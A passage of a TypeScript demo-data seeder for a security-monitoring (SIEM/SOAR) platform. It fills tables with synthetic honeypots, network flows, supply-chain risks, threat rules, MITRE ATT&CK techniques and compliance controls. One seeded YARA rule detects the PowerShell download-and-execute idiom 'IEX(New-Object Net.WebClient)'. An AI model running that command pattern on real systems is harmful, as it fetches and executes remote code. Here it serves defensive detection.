        lastTriggeredAt: triggered ? new Date(now - randInt(1, 40) * HOUR) : null,
        alertSeverity: h.sev,
        responseTemplate: "HTTP/1.1 200 OK\\r\\n\\r\\n<html><body>Loading...</body></html>",
      };
    });
    rec("honeypots", await db.insert(honeypots).values(hpRows as any).onConflictDoNothing().returning({ id: honeypots.id }));
    log.info("Seeded honeypots", { count: hpRows.length });
  } catch (e: any) { log.warn(`honeypots seed skipped: ${e?.message ?? String(e)}`); }

  // ── network_flows (network-flow page) ───────────────────────────────────────
  try {
    const collector = "10.0.0.10";
    const protoMap: Array<[number, string, number]> = [[6, "TCP", 443], [6, "TCP", 22], [17, "UDP", 53], [6, "TCP", 3389], [1, "ICMP", 0], [17, "UDP", 123]];
    const flowRows: any[] = [];
    for (let i = 0; i < 40; i++) {
      const [proto, pname, dport] = pick(protoMap);
      const anomalous = chance(0.2);
      const internal = randIp(pick(["10.0.1", "10.0.2", "10.0.3", "172.16.4"]));
      const external = randExternalIp();
      const outbound = chance(0.5);
      const start = new Date(now - randInt(0, 2 * DAY));
      flowRows.push({
        tenantId,
        collectorIp: collector,
        srcIp: outbound ? internal : external,
        dstIp: outbound ? external : internal,
        srcPort: randInt(1024, 65535),
        dstPort: dport,
        protocol: proto,
        protocolName: pname,
        bytes: randInt(200, 50_000_000),
        packets: randInt(1, 40000),
        durationMs: randInt(1, 600000),
        flowVersion: 9,
        flowDirection: outbound ? "outbound" : "inbound",
        threatScore: anomalous ? randInt(50, 95) : randInt(0, 20),
        isAnomalous: anomalous,
        tags: anomalous ? ["demo", pick(["beaconing", "data-egress", "port-scan"])] : ["demo"],
        flowStartAt: start,
        flowEndAt: new Date(start.getTime() + randInt(1000, 600000)),
      });
    }
    rec("network_flows", await db.insert(networkFlows).values(flowRows).returning({ id: networkFlows.id }));
    log.info("Seeded network flows", { count: flowRows.length });
  } catch (e: any) { log.warn(`network_flows seed skipped: ${e?.message ?? String(e)}`); }

  // ── supply_chain_risks (supply-chain page) ──────────────────────────────────
  try {
    const scDefs = [
      { rt: "malicious_package" as const, sev: "critical" as const, title: "Malicious npm package detected", comp: "event-stream@3.3.6" },
      { rt: "typosquat" as const, sev: "high" as const, title: "Typosquat of popular package", comp: "python-dateutill" },
      { rt: "dependency_confusion" as const, sev: "high" as const, title: "Internal package name resolvable on public registry", comp: "@corp/internal-utils" },
      { rt: "compromised_dependency" as const, sev: "critical" as const, title: "Transitive dependency with known backdoor", comp: "ua-parser-js@0.7.29" },
      { rt: "build_tool_anomaly" as const, sev: "medium" as const, title: "Unexpected network call during build", comp: "webpack build step" },
      { rt: "ci_cd_compromise" as const, sev: "high" as const, title: "Unauthorized modification to CI pipeline", comp: ".github/workflows/deploy.yml" },
    ];
    const scRows = scDefs.map((s) => ({
      tenantId,
      riskType: s.rt,
      severity: s.sev,
      title: s.title,
      description: `Demo supply-chain risk: ${s.title} affecting ${s.comp}.`,
      affectedComponent: s.comp,
      evidence: { detector: "demo-seed", detail: `Flagged ${s.comp} during dependency scan` },
      iocMatches: [],
      status: pick(["active", "investigating"]),
      detectedAt: recentTs(),
    }));
    rec("supply_chain_risks", await db.insert(supplyChainRisks).values(scRows as any).returning({ id: supplyChainRisks.id }));
    log.info("Seeded supply chain risks", { count: scRows.length });
  } catch (e: any) { log.warn(`supply_chain_risks seed skipped: ${e?.message ?? String(e)}`); }

  // ── scheduled_reports (raw-SQL table from reportScheduler.ts) ────────────────
  try {
    const reportDefs = [
      { name: "Weekly Executive Summary", type: "executive", framework: null, schedule: "0 8 * * 1", format: "pdf" },
      { name: "Daily Offense Digest", type: "offenses", framework: null, schedule: "0 7 * * *", format: "json" },
      { name: "PCI DSS Compliance Report", type: "compliance", framework: "PCI_DSS", schedule: "0 6 1 * *", format: "pdf" },
      { name: "SOC 2 Controls Report", type: "compliance", framework: "SOC2", schedule: "0 6 1 * *", format: "pdf" },
      { name: "Monthly Vulnerability Report", type: "vulnerabilities", framework: null, schedule: "0 6 1 * *", format: "csv" },
    ];
    for (const r of reportDefs) {
      await db.execute(sql`
        INSERT INTO scheduled_reports (tenant_id, name, report_type, framework, schedule, recipients, format, last_run_at, next_run_at, is_active)
        VALUES (${tenantId}, ${r.name}, ${r.type}, ${r.framework}, ${r.schedule},
                ${sql`ARRAY['soc@corp.example','ciso@corp.example']::text[]`}, ${r.format},
                ${new Date(now - randInt(1, 7) * DAY)}, ${new Date(now + randInt(1, 7) * DAY)}, true)
      `);
    }
    log.info("Seeded scheduled reports", { count: reportDefs.length });
  } catch (e: any) { log.warn(`scheduled_reports seed skipped: ${e?.message ?? String(e)}`); }

  // ── custom_dashboards (custom-dashboards page) ──────────────────────────────
  try {
    if (seedUserId) {
      const dashDefs = [
        { name: "SOC Overview", desc: "At-a-glance security posture", tags: ["soc", "overview"] },
        { name: "Threat Hunting Board", desc: "IOC hits and hunt results", tags: ["hunting", "ioc"] },
        { name: "Executive Risk Dashboard", desc: "Business-level risk metrics", tags: ["executive"] },
        { name: "Network Traffic Monitor", desc: "Flow volume and anomalies", tags: ["network"] },
      ];
      const dashRows = dashDefs.map((d) => ({
        name: d.name,
        description: d.desc,
        isShared: chance(0.5),
        createdBy: seedUserId!,
        tenantId,
        tags: d.tags,
        layoutConfig: {
          columns: 12,
          widgets: [
            { id: "w1", type: "metric_card", x: 0, y: 0, w: 3, h: 2, dataSource: "offenses" },
            { id: "w2", type: "line_chart", x: 3, y: 0, w: 6, h: 3, dataSource: "security_logs" },
            { id: "w3", type: "bar_chart", x: 9, y: 0, w: 3, h: 3, dataSource: "alerts" },
          ],
        },
      }));
      rec("custom_dashboards", await db.insert(customDashboards).values(dashRows as any).onConflictDoNothing().returning({ id: customDashboards.id }));
      log.info("Seeded custom dashboards", { count: dashRows.length });
    } else {
      log.warn("custom_dashboards seed skipped: no tenant user for createdBy");
    }
  } catch (e: any) { log.warn(`custom_dashboards seed skipped: ${e?.message ?? String(e)}`); }

  // ── threat_rules (threat-rules page) ────────────────────────────────────────
  try {
    const ruleRows: any[] = [];
    const badHashes = ["Emotet dropper", "Cobalt Strike beacon", "AgentTesla stealer", "Qakbot loader", "Mimikatz build"];
    for (let i = 0; i < badHashes.length; i++) {
      ruleRows.push({
        tenantId,
        kind: "hash",
        name: `Block known-bad: ${badHashes[i]}`,
        severity: pick(["critical", "high"]),
        enabled: true,
        definition: { hash: randHex(64), algo: "sha256" },
        source: "demo-seed threat feed",
        createdBy: seedUserId,
      });
    }
    ruleRows.push({
      tenantId,
      kind: "yara",
      name: "YARA: Suspicious PowerShell downloader",
      severity: "high",
      enabled: true,
      definition: { rule: "rule ps_downloader { strings: $a = \"IEX(New-Object Net.WebClient)\" condition: $a }" },
      source: "demo-seed",
      createdBy: seedUserId,
    });
    ruleRows.push({
      tenantId,
      kind: "yara",
      name: "YARA: Ransomware note marker",
      severity: "critical",
      enabled: true,
      definition: { rule: "rule ransom_note { strings: $a = \"YOUR FILES HAVE BEEN ENCRYPTED\" condition: $a }" },
      source: "demo-seed",
      createdBy: seedUserId,
    });
    rec("threat_rules", await db.insert(threatRules).values(ruleRows).onConflictDoNothing().returning({ id: threatRules.id }));
    log.info("Seeded threat rules", { count: ruleRows.length });
  } catch (e: any) { log.warn(`threat_rules seed skipped: ${e?.message ?? String(e)}`); }

  // ── soar_playbook_executions (soar-playbooks history tab) ───────────────────
  try {
    const playbooks = await db.select({ id: soarPlaybooks.id, name: soarPlaybooks.name })
      .from(soarPlaybooks).where(eq(soarPlaybooks.tenantId, tenantId)).limit(20);
    if (playbooks.length > 0) {
      const execRows: any[] = [];
      const numExec = randInt(8, 14);
      for (let i = 0; i < numExec; i++) {
        const pb = pick(playbooks as { id: string; name: string }[]);
        const status = pick(["completed", "completed", "completed", "failed", "running", "cancelled"]);
        const startedAt = new Date(now - randInt(0, 2 * DAY));
        const done = status === "completed" || status === "failed" || status === "cancelled";
        const dur = randInt(2000, 180000);
        const totalSteps = randInt(3, 8);
        const stepsCompleted = status === "completed" ? totalSteps : randInt(0, totalSteps);
        execRows.push({
          playbookId: pb.id,
          triggeredBy: seedUserId,
          triggerSource: pick(["manual", "alert", "offense", "schedule"]),
          triggerEntityType: pick(["alert", "offense", "log"]),
          status,
          startedAt,
          completedAt: done ? new Date(startedAt.getTime() + dur) : null,
          duration: done ? dur : null,
          currentStep: status === "running" ? stepsCompleted : totalSteps,
          totalSteps,
          stepsCompleted,
          stepsFailed: status === "failed" ? randInt(1, 2) : 0,
          executionLog: [{ step: 1, action: "enrichment", result: "ok" }, { step: 2, action: "block_ip", result: done ? "ok" : "pending" }],
          errorMessage: status === "failed" ? "Step timed out contacting firewall API (demo)" : null,
          tenantId,
        });
      }
      rec("soar_playbook_executions", await db.insert(soarPlaybookExecutions).values(execRows).returning({ id: soarPlaybookExecutions.id }));

      // Reconcile the parent playbook's rollup counters with the execution rows
      // we just seeded. Without this the soar_playbook_executions history tab
      // shows runs while the playbook card's executionCount stays 0 (the live
      // executePlaybook() and megaSeeder both maintain these counters, so demo
      // data must too, or the UI and history disagree).
      const stats = new Map<string, { total: number; success: number; failure: number; last: Date }>();
      for (const r of execRows) {
        const s = stats.get(r.playbookId) ?? { total: 0, success: 0, failure: 0, last: r.startedAt };
        s.total += 1;
        if (r.status === "completed") s.success += 1;
        else if (r.status === "failed") s.failure += 1;
        const when: Date = r.completedAt ?? r.startedAt;
        if (when > s.last) s.last = when;
        stats.set(r.playbookId, s);
      }
      for (const [pbId, s] of stats) {
        await db.update(soarPlaybooks).set({
          executionCount: sql`COALESCE(execution_count, 0) + ${s.total}`,
          successCount: sql`COALESCE(success_count, 0) + ${s.success}`,
          failureCount: sql`COALESCE(failure_count, 0) + ${s.failure}`,
          lastExecutedAt: s.last,
        }).where(eq(soarPlaybooks.id, pbId));
      }
      log.info("Seeded SOAR playbook executions", { count: execRows.length });
    } else {
      log.warn("soar_playbook_executions seed skipped: no startup-seeded playbooks for tenant");
    }
  } catch (e: any) { log.warn(`soar_playbook_executions seed skipped: ${e?.message ?? String(e)}`); }
}

/**
 * Main seeding entry point
 */
export async function seedDemoData(opts: SeedOptions): Promise<{
  scenarios: string[];
  totals: { logs: number; alerts: number; offenses: number };
}> {
  const scenarios: string[] = [];
  const totals = { logs: 0, alerts: 0, offenses: 0 };
  const which = opts.scenario || "all";

  log.info("Seeding demo data", { tenantId: opts.tenantId, scenario: which });

  await ensureDemoLedgerTable();
  const _ledger: Array<{ table: string; id: string }> = [];
  const _out = await seedLedgerCtx.run(_ledger, async () => {

  if (which === "all" || which === "ssh_brute_force") {
    const r = await seedSshBruteForce(opts.tenantId);
    scenarios.push("SSH Brute Force → Compromise");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "ransomware") {
    const r = await seedRansomware(opts.tenantId);
    scenarios.push("Ransomware: Mass File Encryption");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  if (which === "all" || which === "insider_threat") {
    const r = await seedInsiderThreat(opts.tenantId);
    scenarios.push("Insider Threat: Anomalous Data Access");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  // Broad randomized noise so every page/engine has data. Seeded MITRE
  // techniques must exist first for coverage mapping, so run after them below
  // is not required — random alerts reference technique IDs by string.
  if (which === "all" || which === "random") {
    const r = await seedRandomActivity(opts.tenantId);
    scenarios.push("Randomized Activity (broad coverage)");
    totals.logs += r.logs;
    totals.alerts += r.alerts;
    totals.offenses += r.offenses;
  }

  await seedMitreTechniques();
  await seedComplianceFrameworks(opts.tenantId);
  await seedUebaRiskRules(opts.tenantId);
  // Login/audit events, log sources and assets so the security, source-health
  // and asset dashboard modules light up too.
  try {
    await seedSupportingTelemetry(opts.tenantId);
  } catch (err: any) {
    log.warn(`Supporting telemetry seed skipped: ${err?.message ?? String(err)}`);
  }

  // FIM (file-integrity) and SCA (compliance-sca) logs for the compliance page tabs.
  try {
    await seedFimScaLogs(opts.tenantId);
  } catch (err: any) {
    log.warn(`FIM/SCA logs seed skipped: ${err?.message ?? String(err)}`);
  }

  // Feature-page tables (vulnerabilities, entity profiling, attack paths, dark web,
  // deception, network flows, supply chain, scheduled reports, custom dashboards,
  // threat rules, SOAR executions) so those pages aren't empty after demo seed.
  try {
    await seedFeatureTables(opts.tenantId);
  } catch (err: any) {
    log.warn(`Feature tables seed skipped: ${err?.message ?? String(err)}`);
  }

  // Run the real causality/attack-chain engine over the freshly seeded alerts,
  // anomalies and logs so attack chains and the unified timeline populate too.
  // Best-effort — never fail the seed if the engine has nothing to chain yet.
  try {
    const causal = await runCausalityAnalysis(opts.tenantId);
    log.info("Causality analysis over demo data", causal);
  } catch (err: any) {
    log.warn(`Causality analysis skipped: ${err?.message ?? String(err)}`);
  }

  // Populate the hourly rollup tables the dashboard "top by source/level/category"
  // and "unique users/IPs" widgets read from — the refresher only covers a trailing
  // 2h window, so freshly seeded logs spanning ~2 days need an explicit backfill.
  // Best-effort: a rollup failure must not fail the whole seed.
  try {
    const rows = await backfillRollups("3 days");
    log.info("Backfilled log rollups over demo data", { rows });
  } catch (err: any) {
    log.warn(`Rollup backfill skipped: ${err?.message ?? String(err)}`);
  }

  log.info("Demo data seeded", totals);
  return { scenarios, totals };

  }); // end seedLedgerCtx.run

  // Flush the recorded ids so a later purge can delete exactly these rows.
  if (_ledger.length > 0) {
    const rows = _ledger.map(e => ({ tenantId: opts.tenantId, tableName: e.table, rowId: e.id }));
    for (let i = 0; i < rows.length; i += 1000) {
      try { await db.insert(demoSeedLedger).values(rows.slice(i, i + 1000)); }
      catch (err: any) { log.warn(`demo ledger flush chunk failed: ${err?.message ?? String(err)}`); }
    }
    log.info("Recorded demo-seed ledger", { tenantId: opts.tenantId, rows: rows.length });
  }
  return _out;
}

async function seedMitreTechniques(): Promise<void> {
  const existing = await db.select({ id: mitreAttackTechniques.id }).from(mitreAttackTechniques).limit(1);
  if (existing.length > 0) return; // Already seeded

  const techniques = [
    { id: "T1566", name: "Phishing", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may send phishing messages to gain access to victim systems." },
    { id: "T1566.001", name: "Spearphishing Attachment", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: true, parentTechniqueId: "T1566", description: "Adversaries may send spearphishing emails with a malicious attachment." },
    { id: "T1078", name: "Valid Accounts", tacticIds: ["initial-access","persistence","privilege-escalation","defense-evasion"], tacticNames: ["Initial Access","Persistence","Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may obtain and abuse credentials of existing accounts." },
    { id: "T1059", name: "Command and Scripting Interpreter", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse command and script interpreters to execute commands." },
    { id: "T1059.001", name: "PowerShell", tacticIds: ["execution"], tacticNames: ["Execution"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1059", description: "Adversaries may abuse PowerShell commands and scripts." },
    { id: "T1055", name: "Process Injection", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may inject code into processes to evade process-based defenses." },
    { id: "T1110", name: "Brute Force", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may use brute force techniques to gain access to accounts." },
    { id: "T1110.001", name: "Password Guessing", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries with no prior knowledge of legitimate credentials may guess passwords." },
    { id: "T1110.003", name: "Password Spraying", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: true, parentTechniqueId: "T1110", description: "Adversaries may use a single or small list of commonly used passwords against many accounts." },
    { id: "T1003", name: "OS Credential Dumping", tacticIds: ["credential-access"], tacticNames: ["Credential Access"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to dump credentials to obtain account login and credential material." },
    { id: "T1021", name: "Remote Services", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may use valid accounts to log into a service specifically designed to accept remote connections." },
    { id: "T1021.001", name: "Remote Desktop Protocol", tacticIds: ["lateral-movement"], tacticNames: ["Lateral Movement"], platforms: ["Windows"], isSubtechnique: true, parentTechniqueId: "T1021", description: "Adversaries may use valid accounts to log into a computer using the Remote Desktop Protocol." },
    { id: "T1486", name: "Data Encrypted for Impact", tacticIds: ["impact"], tacticNames: ["Impact"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may encrypt data on target systems to interrupt availability." },
    { id: "T1041", name: "Exfiltration Over C2 Channel", tacticIds: ["exfiltration"], tacticNames: ["Exfiltration"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may steal data by exfiltrating it over an existing command and control channel." },
    { id: "T1071", name: "Application Layer Protocol", tacticIds: ["command-and-control"], tacticNames: ["Command and Control"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may communicate using application layer protocols to avoid detection." },
    { id: "T1083", name: "File and Directory Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may enumerate files and directories to find specific files of interest." },
    { id: "T1082", name: "System Information Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get detailed information about the operating system." },
    { id: "T1057", name: "Process Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get information about running processes on a system." },
    { id: "T1053", name: "Scheduled Task/Job", tacticIds: ["execution","persistence","privilege-escalation"], tacticNames: ["Execution","Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may abuse task scheduling functionality to facilitate initial or recurring execution." },
    { id: "T1190", name: "Exploit Public-Facing Application", tacticIds: ["initial-access"], tacticNames: ["Initial Access"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may attempt to exploit a weakness in an Internet-facing host or system." },
    { id: "T1040", name: "Network Sniffing", tacticIds: ["credential-access","discovery"], tacticNames: ["Credential Access","Discovery"], platforms: ["Windows","macOS","Linux","Network"], isSubtechnique: false, description: "Adversaries may sniff network traffic to capture information about an environment." },
    { id: "T1046", name: "Network Service Discovery", tacticIds: ["discovery"], tacticNames: ["Discovery"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to get a listing of services running on remote hosts." },
    { id: "T1136", name: "Create Account", tacticIds: ["persistence"], tacticNames: ["Persistence"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may create an account to maintain access to victim systems." },
    { id: "T1098", name: "Account Manipulation", tacticIds: ["persistence","privilege-escalation"], tacticNames: ["Persistence","Privilege Escalation"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may manipulate accounts to maintain access to victim systems." },
    { id: "T1562", name: "Impair Defenses", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux","Cloud"], isSubtechnique: false, description: "Adversaries may maliciously modify components of a victim environment to hinder defensive mechanisms." },
    { id: "T1027", name: "Obfuscated Files or Information", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to make an executable or file difficult to discover or analyze." },
    { id: "T1548", name: "Abuse Elevation Control Mechanism", tacticIds: ["privilege-escalation","defense-evasion"], tacticNames: ["Privilege Escalation","Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may circumvent mechanisms designed to control elevated privileges." },
    { id: "T1560", name: "Archive Collected Data", tacticIds: ["collection"], tacticNames: ["Collection"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may compress and/or encrypt data that is collected prior to exfiltration." },
    { id: "T1036", name: "Masquerading", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may attempt to manipulate features of their artifacts to make them appear legitimate." },
    { id: "T1070", name: "Indicator Removal", tacticIds: ["defense-evasion"], tacticNames: ["Defense Evasion"], platforms: ["Windows","macOS","Linux"], isSubtechnique: false, description: "Adversaries may delete or modify artifacts generated within systems to remove evidence." },
  ];

  await db.insert(mitreAttackTechniques).values(techniques).onConflictDoNothing();
  log.info("Seeded MITRE ATT&CK techniques", { count: techniques.length });
}

async function seedComplianceFrameworks(tenantId: string): Promise<void> {
  const existing = await db.select({ id: complianceFrameworks.id })
    .from(complianceFrameworks)
    .where(eq(complianceFrameworks.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  // Each framework gets a small, realistic set of controls with mixed
  // pass/fail/partial status so the compliance page shows non-zero
  // control counts and a coverage % instead of "0 controls / 0%".
  const statuses = ["pass", "pass", "pass", "partial", "fail"] as const;
  const mkControls = (defs: Array<[string, string]>) =>
    defs.map(([controlId, description], i) => {
      const status = statuses[i % statuses.length];
      return {
        controlId,
        description,
        status,
        evidence: status === "pass"
          ? "Automated evidence collected from SIEM telemetry."
          : status === "partial"
          ? "Partial coverage — some assets pending remediation."
          : "Control gap detected — remediation required.",
      };
    });

  const frameworkDefs = [
    { name: "ISO 27001", description: "Information security management systems standard", version: "2022", controls: mkControls([
      ["A.5.1", "Information security policies defined and approved"],
      ["A.8.2", "Privileged access rights restricted and reviewed"],
      ["A.8.15", "Logging of user activities and security events"],
      ["A.8.16", "Monitoring of networks, systems and applications"],
      ["A.8.24", "Use of cryptography to protect information"],
      ["A.5.30", "ICT readiness for business continuity"],
    ]) },
    { name: "NIST CSF", description: "NIST Cybersecurity Framework", version: "1.1", controls: mkControls([
      ["ID.AM-1", "Physical devices and systems are inventoried"],
      ["PR.AC-4", "Access permissions managed with least privilege"],
      ["DE.CM-1", "Networks monitored to detect cybersecurity events"],
      ["DE.AE-3", "Event data aggregated and correlated"],
      ["RS.RP-1", "Response plan executed during/after an incident"],
    ]) },
    { name: "PCI DSS", description: "Payment Card Industry Data Security Standard", version: "4.0", controls: mkControls([
      ["1.2", "Network security controls configuration"],
      ["8.3", "Strong authentication for users and administrators"],
      ["10.2", "Audit logs capture all access to system components"],
      ["10.4", "Audit logs reviewed to identify anomalies"],
      ["11.5", "Intrusion detection/prevention techniques deployed"],
      ["12.10", "Incident response plan implemented and tested"],
    ]) },
    { name: "SOC 2", description: "Service Organization Control 2 standard", version: "Type II", controls: mkControls([
      ["CC6.1", "Logical access security controls implemented"],
      ["CC6.6", "Boundary protection restricts unauthorized access"],
      ["CC7.2", "Security events monitored and analyzed"],
      ["CC7.3", "Security incidents evaluated and responded to"],
      ["CC8.1", "Change management process controls changes"],
    ]) },
    { name: "HIPAA", description: "Health Insurance Portability and Accountability Act", version: "2023", controls: mkControls([
      ["164.308(a)(1)", "Security management process / risk analysis"],
      ["164.308(a)(5)", "Security awareness and training"],
      ["164.312(a)(1)", "Access control to ePHI"],
      ["164.312(b)", "Audit controls record system activity"],
      ["164.312(e)(1)", "Transmission security for ePHI"],
    ]) },
  ];
  const frameworks = frameworkDefs.map((f) => ({
    name: f.name, description: f.description, version: f.version, tenantId,
    controls: f.controls as any[], controlCount: f.controls.length,
  }));
  await db.insert(complianceFrameworks).values(frameworks).onConflictDoNothing();
  log.info("Seeded compliance frameworks", { count: frameworks.length });
}

async function seedUebaRiskRules(tenantId: string): Promise<void> {
  const existing = await db.select({ id: uebaRiskRules.id })
    .from(uebaRiskRules)
    .where(eq(uebaRiskRules.tenantId, tenantId))
    .limit(1);
  if (existing.length > 0) return;

  // conditions use the engine's {field, operator, value}[] contract (AND-combined),
  // evaluated by uebaEngine.evaluateRiskRules against per-entity aggregates over the
  // recent-log window (eventCount, failedAuthCount, distinctSourceIps,
  // distinctDestinations, distinctPorts, fileAccessCount, loginHour).
  const rules = [
    { name: "After-hours Login", description: "Activity outside normal business hours (late evening)", ruleCategory: "authentication" as const, isEnabled: true, conditions: [{ field: "loginHour", operator: "gte", value: 20 }], riskScoreImpact: 40, anomalyType: "after_hours_login", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Mass File Access", description: "Accessing an unusually large number of files", ruleCategory: "data_access" as const, isEnabled: true, conditions: [{ field: "fileAccessCount", operator: "gte", value: 100 }], riskScoreImpact: 60, anomalyType: "mass_file_access", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Repeated Auth Failures", description: "Repeated failed authentication (possible privilege escalation)", ruleCategory: "privilege" as const, isEnabled: true, conditions: [{ field: "failedAuthCount", operator: "gte", value: 3 }], riskScoreImpact: 75, anomalyType: "privilege_escalation", anomalySeverity: "high" as const, tenantId, isSystemRule: true },
    { name: "Fan-out Source IPs", description: "One account active from many distinct source IPs", ruleCategory: "location" as const, isEnabled: true, conditions: [{ field: "distinctSourceIps", operator: "gte", value: 5 }], riskScoreImpact: 55, anomalyType: "unusual_location", anomalySeverity: "medium" as const, tenantId, isSystemRule: true },
    { name: "Lateral Movement Indicator", description: "Access to multiple systems in a short time", ruleCategory: "behavior" as const, isEnabled: true, conditions: [{ field: "distinctDestinations", operator: "gte", value: 5 }], riskScoreImpact: 80, anomalyType: "lateral_movement", anomalySeverity: "critical" as const, tenantId, isSystemRule: true },
  ];
  await db.insert(uebaRiskRules).values(rules).onConflictDoNothing();
  log.info("Seeded UEBA risk rules", { count: rules.length });
}
